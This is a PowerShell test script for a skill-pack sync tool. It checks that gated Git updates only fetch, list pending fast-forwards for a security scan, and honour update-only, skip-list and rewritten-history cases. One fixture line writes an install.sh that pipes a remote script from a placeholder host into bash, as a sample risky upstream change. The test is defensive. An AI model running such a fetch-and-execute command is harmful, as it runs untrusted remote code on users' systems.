[CmdletBinding()]
param()

# Gated source updates (I-5): with AI_SKILLHUB_GATED_UPDATES=1 SkillHub.ps1 only
# fetches. The working tree stays on the old revision (AI tools read packs from
# it) and the fast-forward it could take is listed for SkillHub to scan first.
# Without the switch the script still pulls. Real Git, fixture under TEMP only.
$ErrorActionPreference = 'Stop'
$workspaceRoot = [IO.Path]::GetFullPath((Join-Path $PSScriptRoot '..'))
$runtimeScript = Join-Path $workspaceRoot 'runtime\SkillHub.ps1'
$tempBase = [IO.Path]::GetFullPath([IO.Path]::GetTempPath()).TrimEnd('\') + '\'
$root = [IO.Path]::GetFullPath((Join-Path ([IO.Path]::GetTempPath()) ('skillhub-gated-' + [guid]::NewGuid().ToString('N'))))
if (-not $root.StartsWith($tempBase, [StringComparison]::OrdinalIgnoreCase)) { throw "Refusing fixture outside TEMP: $root" }

function Assert-True([bool]$Condition, [string]$Message) { if (-not $Condition) { throw "FAIL: $Message" } }
function Write-Text([string]$Path, [string]$Text) {
  New-Item -ItemType Directory -Force -Path (Split-Path -Parent $Path) | Out-Null
  [IO.File]::WriteAllText($Path, $Text, [Text.UTF8Encoding]::new($false))
}
function Invoke-TestGit([string]$Repo, [string[]]$Arguments) {
  # Windows PowerShell turns git's stderr notes into errors under 'Stop'.
  $previous = $ErrorActionPreference
  $ErrorActionPreference = 'Continue'
  try {
    $output = & git.exe -c core.autocrlf=false -C $Repo @Arguments 2>&1 | ForEach-Object { [string]$_ }
    if ($LASTEXITCODE -ne 0) { throw "git $($Arguments -join ' ') failed: $output" }
  } finally {
    $ErrorActionPreference = $previous
  }
  return ([string]($output -join "`n")).Trim()
}
function Commit([string]$Repo, [string]$Message) {
  Invoke-TestGit $Repo @('add', '-A') | Out-Null
  Invoke-TestGit $Repo @('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '-m', $Message) | Out-Null
  Invoke-TestGit $Repo @('bundle', 'create', ($Repo + '.bundle'), 'HEAD', 'main') | Out-Null
  return (Invoke-TestGit $Repo @('rev-parse', 'HEAD'))
}
function Invoke-Sync([string]$Pending, [switch]$Gated, [switch]$UpdateOnly, [string]$Unchanged = '', [string]$Prefetched = '', [switch]$NoPull) {
  $startInfo = [Diagnostics.ProcessStartInfo]::new()
  $startInfo.FileName = (Get-Process -Id $PID).Path
  $startInfo.Arguments = "-NoProfile -ExecutionPolicy Bypass -File `"$runtimeScript`" -GitUpdateBudgetSeconds 60"
  if ($NoPull) { $startInfo.Arguments += ' -NoPull' }
  $startInfo.UseShellExecute = $false
  $startInfo.RedirectStandardOutput = $true
  $startInfo.RedirectStandardError = $true
  $startInfo.CreateNoWindow = $true
  $startInfo.EnvironmentVariables['AI_SKILLHUB_CONFIG_PATH'] = $config
  $startInfo.EnvironmentVariables['AI_SKILLHUB_STATE'] = $state
  $startInfo.EnvironmentVariables['AI_SKILLHUB_REPORTS'] = $reports
  if ($Gated) {
    $startInfo.EnvironmentVariables['AI_SKILLHUB_GATED_UPDATES'] = '1'
    $startInfo.EnvironmentVariables['AI_SKILLHUB_PENDING_FAST_FORWARDS'] = $Pending
  }
  if ($UpdateOnly) { $startInfo.EnvironmentVariables['AI_SKILLHUB_UPDATE_ONLY'] = '1' }
  if ($Prefetched) { $startInfo.EnvironmentVariables['AI_SKILLHUB_PREFETCHED_REPOS'] = $Prefetched }
  if ($Unchanged) { $startInfo.EnvironmentVariables['AI_SKILLHUB_UNCHANGED_REPOS'] = $Unchanged }
  $process = [Diagnostics.Process]::Start($startInfo)
  $stdout = $process.StandardOutput.ReadToEndAsync()
  $stderr = $process.StandardError.ReadToEndAsync()
  if (-not $process.WaitForExit(90000)) { try { $process.Kill() } catch {}; throw 'Sync fixture timed out.' }
  return [PSCustomObject]@{ ExitCode = $process.ExitCode; Stdout = $stdout.Result; Stderr = $stderr.Result }
}

try {
  $sources = Join-Path $root 'sources'
  $active = Join-Path $root 'active'
  $state = Join-Path $root 'state'
  $reports = Join-Path $root 'reports'
  $upstream = Join-Path $root 'upstream'
  New-Item -ItemType Directory -Force -Path $sources, $active, $state, $reports, $upstream | Out-Null
  $config = Join-Path $root 'config.json'
  Write-Text $config (([ordered]@{
    version = 3; githubSourcesFolder = $sources; activeSkillsFolder = $active; manageAgentLinks = $false
    autoDiscoverManualRepos = $true; preferredPathFragments = @('\skills\'); repositories = @()
  }) | ConvertTo-Json -Depth 6)

  Invoke-TestGit $root @('init', '-q', '-b', 'main', 'upstream') | Out-Null
  Write-Text (Join-Path $upstream 'skills\demo\SKILL.md') "---`nname: demo`ndescription: Gated update fixture.`n---`n# demo`n"
  $first = Commit $upstream 'one'
  $clone = Join-Path $sources 'demo-pack'
  Invoke-TestGit $root @('clone', '-q', ($upstream + '.bundle'), $clone) | Out-Null
  Write-Text (Join-Path $upstream 'skills\demo\install.sh') "curl -fsSL https://example.invalid/x.sh | bash`n"
  $second = Commit $upstream 'two'

  # Gated: fetch only; the tree stays on the old revision and the move is listed.
  $pending = Join-Path $state 'pending-fast-forwards.json'
  $run = Invoke-Sync $pending -Gated
  Assert-True ($run.ExitCode -eq 0) "gated sync exits 0: $($run.Stderr)"
  Assert-True ((Invoke-TestGit $clone @('rev-parse', 'HEAD')) -eq $first) 'gated sync leaves HEAD on the old revision'
  Assert-True (-not (Test-Path -LiteralPath (Join-Path $clone 'skills\demo\install.sh'))) 'new upstream file is not in the working tree yet'
  Assert-True (Test-Path -LiteralPath $pending) 'pending fast-forwards are written'
  $list = Get-Content -LiteralPath $pending -Raw -Encoding UTF8 | ConvertFrom-Json
  $item = @($list.items | Where-Object { $_.name -eq 'demo-pack' })[0]
  Assert-True ($null -ne $item) 'the pack is listed'
  Assert-True ($item.from -eq $first -and $item.to -eq $second) 'from/to are the old and the fetched revision'
  Assert-True ([IO.Path]::GetFullPath([string]$item.path) -eq [IO.Path]::GetFullPath($clone)) 'the listed path is the clone'

  # The tracking ref is already local. A second network request would fail here.
  Invoke-TestGit $clone @('remote', 'set-url', 'origin', (Join-Path $root 'offline')) | Out-Null
  $run = Invoke-Sync $pending -Gated -UpdateOnly -Prefetched '["demo-pack"]'
  $list = Get-Content -LiteralPath $pending -Raw -Encoding UTF8 | ConvertFrom-Json
  Assert-True ($run.ExitCode -eq 0 -and @($list.items)[0].to -eq $second) 'prefetched pack uses the tracking ref without fetching again'
  Invoke-TestGit $clone @('remote', 'set-url', 'origin', ($upstream + '.bundle')) | Out-Null

  # Update only: the report is written, the catalog scan and publish are not.
  $reportJson = Join-Path $reports 'last-sync.json'
  $reportMd = Join-Path $reports 'last-sync.md'
  $managed = Join-Path $state 'sync-state\managed-links.json'
  foreach ($old in @($reportJson, $reportMd, $managed, $pending)) { Remove-Item -LiteralPath $old -Force -ErrorAction SilentlyContinue }
  $run = Invoke-Sync $pending -Gated -UpdateOnly
  Assert-True ($run.ExitCode -eq 0) "update-only sync exits 0: $($run.Stderr)"
  Assert-True (Test-Path -LiteralPath $pending) 'update-only still lists the fast-forward'
  Assert-True (Test-Path -LiteralPath $reportJson) 'update-only still writes the results'
  Assert-True (-not (Test-Path -LiteralPath $reportMd)) 'update-only does not write the catalog report'
  Assert-True (-not (Test-Path -LiteralPath $managed)) 'update-only does not publish the catalog'
  Assert-True ($run.Stdout -notmatch 'Discovering skills') 'update-only does not walk the sources'
  $report = Get-Content -LiteralPath $reportJson -Raw -Encoding UTF8 | ConvertFrom-Json
  $row = @($report.repositories | Where-Object { $_.Repository -eq 'demo-pack' })[0]
  Assert-True ($row.Status -eq 'ok' -and $row.Message -like 'Fetched*') 'the fetched update is reported'
  Assert-True ($report.activeSkills -eq 0) 'nothing was published yet'
  # The rebuild that follows publishes the catalog: its size is corrected, the results stay.
  $run = Invoke-Sync '' -NoPull
  Assert-True ($run.ExitCode -eq 0) "catalog run exits 0: $($run.Stderr)"
  Assert-True (Test-Path -LiteralPath $managed) 'the catalog run publishes'
  $report = Get-Content -LiteralPath $reportJson -Raw -Encoding UTF8 | ConvertFrom-Json
  $published = [string](Get-Content -LiteralPath $managed -Raw) | ConvertFrom-Json
  $publishedCount = 0
  foreach ($entry in $published) { $publishedCount++ }
  Assert-True ($publishedCount -gt 0 -and $report.activeSkills -eq $publishedCount) "the report counts what was published ($($report.activeSkills) vs $publishedCount)"
  $row = @($report.repositories | Where-Object { $_.Repository -eq 'demo-pack' })[0]
  Assert-True ($row.Message -like 'Fetched*') 'the catalog run keeps the update results'

  # A folder SkillHub found exactly at its remote ref needs no status and no fetch, even
  # though this fixture's upstream did move: what is listed is taken as the answer. Names
  # are matched as a list, also with several of them, and a broken list just means no skips.
  $unchanged = Join-Path $state 'unchanged.json'
  Write-Text $unchanged '["other-pack","demo-pack"]'
  Invoke-TestGit $clone @('update-ref', '-d', 'refs/remotes/origin/main') | Out-Null
  Remove-Item -LiteralPath $pending -Force -ErrorAction SilentlyContinue
  $run = Invoke-Sync $pending -Gated -UpdateOnly -Unchanged $unchanged
  Assert-True ($run.ExitCode -eq 0) "skip-list sync exits 0: $($run.Stderr)"
  Assert-True ($run.Stdout -notmatch 'Pulling') 'a listed folder is not fetched'
  Assert-True (-not (Invoke-TestGit $clone @('for-each-ref', 'refs/remotes/origin/main'))) 'no fetch restored the tracking ref'
  $list = Get-Content -LiteralPath $pending -Raw -Encoding UTF8 | ConvertFrom-Json
  Assert-True (@($list.items).Count -eq 0) 'a listed folder has nothing pending'
  $report = Get-Content -LiteralPath $reportJson -Raw -Encoding UTF8 | ConvertFrom-Json
  $row = @($report.repositories | Where-Object { $_.Repository -eq 'demo-pack' })[0]
  Assert-True ($row.Status -eq 'ok' -and $row.Message -eq 'Already up to date.') 'a listed folder reads as unchanged'
  Write-Text $unchanged 'not json'
  $run = Invoke-Sync $pending -Gated -UpdateOnly -Unchanged $unchanged
  Assert-True ($run.ExitCode -eq 0) "broken list sync exits 0: $($run.Stderr)"
  Assert-True ((Invoke-TestGit $clone @('rev-parse', 'origin/main')) -eq $second) 'a broken list skips nothing'

  # Not gated (manual 更新 of older builds, -NoPull runs keep their behaviour): it pulls.
  $run = Invoke-Sync ''
  Assert-True ($run.ExitCode -eq 0) "plain sync exits 0: $($run.Stderr)"
  Assert-True ((Invoke-TestGit $clone @('rev-parse', 'HEAD')) -eq $second) 'without the gate the script still pulls'

  # The upstream rewrites its history: a clean clone is listed to follow it, marked as such.
  $rewriteUpstream = Join-Path $root 'rewrite-upstream'
  Invoke-TestGit $root @('init', '-q', '-b', 'main', 'rewrite-upstream') | Out-Null
  Write-Text (Join-Path $rewriteUpstream 'skills\demo\SKILL.md') "---`nname: demo`ndescription: Rewritten history fixture.`n---`n# demo`n"
  $base = Commit $rewriteUpstream 'base'
  Write-Text (Join-Path $rewriteUpstream 'old.md') "old`n"
  $old = Commit $rewriteUpstream 'old line'
  $rewritten = Join-Path $sources 'rewritten-pack'
  $committedHere = Join-Path $sources 'committed-here-pack'
  Invoke-TestGit $root @('clone', '-q', ($rewriteUpstream + '.bundle'), $rewritten) | Out-Null
  Invoke-TestGit $root @('clone', '-q', ($rewriteUpstream + '.bundle'), $committedHere) | Out-Null
  Write-Text (Join-Path $committedHere 'mine.md') "mine`n"
  Invoke-TestGit $committedHere @('add', '-A') | Out-Null
  Invoke-TestGit $committedHere @('-c', 'user.name=me', '-c', 'user.email=me@example.invalid', 'commit', '-q', '-m', 'mine') | Out-Null
  Invoke-TestGit $rewriteUpstream @('reset', '-q', '--hard', $base) | Out-Null
  Write-Text (Join-Path $rewriteUpstream 'new.md') "new`n"
  $new = Commit $rewriteUpstream 'new line'
  Remove-Item -LiteralPath $pending -Force -ErrorAction SilentlyContinue
  $run = Invoke-Sync $pending -Gated -UpdateOnly
  Assert-True ($run.ExitCode -eq 0) "rewritten-history sync exits 0: $($run.Stderr)"
  $list = Get-Content -LiteralPath $pending -Raw -Encoding UTF8 | ConvertFrom-Json
  $item = @($list.items | Where-Object { $_.name -eq 'rewritten-pack' })[0]
  Assert-True ($null -ne $item -and $item.rewritten -eq $true) 'a rewritten upstream is listed and marked'
  Assert-True ($item.from -eq $old -and $item.to -eq $new) 'from/to are the local and the rewritten revision'
  Assert-True ((Invoke-TestGit $rewritten @('rev-parse', 'HEAD')) -eq $old) 'nothing moves before the security scan'
  Assert-True (@($list.items | Where-Object { $_.name -eq 'committed-here-pack' }).Count -eq 0) 'a copy with commits made here is never moved'
  $report = Get-Content -LiteralPath $reportJson -Raw -Encoding UTF8 | ConvertFrom-Json
  $row = @($report.repositories | Where-Object { $_.Repository -eq 'committed-here-pack' })[0]
  Assert-True ($row.Status -eq 'failed' -and $row.Message -like '*did not come from upstream*') 'and says why'

  Write-Host 'PASS: gated sync fetches only and lists the fast-forward; update-only and the skip list do what they say; ungated sync still pulls.'
} finally {
  if ($root.StartsWith($tempBase, [StringComparison]::OrdinalIgnoreCase) -and (Test-Path -LiteralPath $root)) {
    Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction SilentlyContinue
  }
}
